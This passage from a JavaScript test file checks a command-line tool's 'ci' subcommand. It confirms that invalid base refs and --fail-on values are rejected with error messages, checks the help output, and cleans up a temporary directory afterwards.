    assert.match(flag.stderr, /invalid base ref/);
    const bad = await cli(['ci', '--base', 'x', '--fail-on', 'sometimes'], { cwd: tmp, env });
    assert.equal(bad.code, 1);
    assert.match(bad.stderr, /invalid --fail-on/);
    if (hasGit) {
      const missing = await cli(['ci', '--base', 'nope'], { cwd: tmp, env });
      assert.equal(missing.code, 1);
      assert.match(missing.stderr, /cannot resolve base ref "nope"/);
    }
    const help = await cli(['--help'], { cwd: tmp, env });
    assert.match(help.stdout, /banshee ci --base REF/);
    assert.match(help.stdout, /--fail-on/);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});
